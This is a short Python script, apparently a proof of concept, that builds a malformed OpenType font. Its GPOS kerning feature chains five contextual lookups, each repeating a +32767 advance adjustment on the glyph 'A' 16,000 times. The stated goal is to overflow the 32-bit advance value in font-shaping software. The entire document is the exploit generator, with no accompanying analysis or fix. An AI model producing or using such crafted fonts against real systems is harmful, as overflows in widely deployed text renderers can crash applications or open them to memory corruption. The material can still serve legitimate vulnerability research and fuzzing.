"""Writes a font whose first glyph gets more advance than 32 bits hold: overflow.py OUT.
Five context lookups each run one single adjustment of +32767 on "A" 16,000 times."""
import struct,sys
H=lambda *v: struct.pack('>%dH'%len(v),*[x&0xFFFF for x in v]); L=lambda *v: struct.pack('>%dI'%len(v),*v)
cov=lambda g: H(1,1,g)
def lookup(kind,sub): return H(9,0,1,8)+H(1,kind)+L(8)+sub     # by extension, for 32-bit offsets
single=H(1,8,4,32767)+cov(1)                                  # value format 4: advance
n=16000; context=H(3,1,n,8+4*n)+H(0,0)*n+cov(1)
subs=[lookup(1,single)]+[lookup(7,context)]*5
def lookups():
    head=2+2*len(subs); offs=[]; at=head
    ext=b''; body=b''; e=at+16*len(subs)
    for s in subs:
        offs.append(at); at+=16
    data=b''; base=head+16*len(subs)
    recs=b''
    for i,s in enumerate(subs):
        kind=struct.unpack('>H',s[10:12])[0]; sub=s[16:]
        recs+=H(9,0,1,8)+H(1,kind)+L(base+len(data)-(offs[i]+8)); data+=sub
    return H(len(subs),*offs)+recs+data
script=H(1)+b'DFLT'+H(8)+H(4,0)+H(0,0xFFFF,1,0)
feature=H(1)+b'kern'+H(8)+H(0,5,1,2,3,4,5)
gpos=H(1,0,10,10+len(script),10+len(script)+len(feature))+script+feature+lookups()
head=L(0x10000,0x10000,0,0x5F0F3CF5)+H(0,1000)+bytes(16)+H(0,0,1000,1000,0,8,2,0,0)
hhea=L(0x10000)+H(800,-200,0,600)+bytes(22)+H(3)
hmtx=H(600,0)*3
cmap=H(0,1,3,10)+L(12)+H(12,0)+L(28,0,1)+L(65,66,1)
os2=H(4)+bytes(94)
tables={b'GPOS':gpos,b'OS/2':os2,b'cmap':cmap,b'head':head,b'hhea':hhea,b'hmtx':hmtx,b'maxp':L(0x5000)+H(3)}
k=len(tables); out=L(0x10000)+H(k,64,2,k*16-64); at=12+16*k; body=b''
for t in sorted(tables):
    d=tables[t]; out+=t+L(0,at+len(body),len(d)); body+=d+bytes(-len(d)%4)
open(sys.argv[1],'wb').write(out+body)
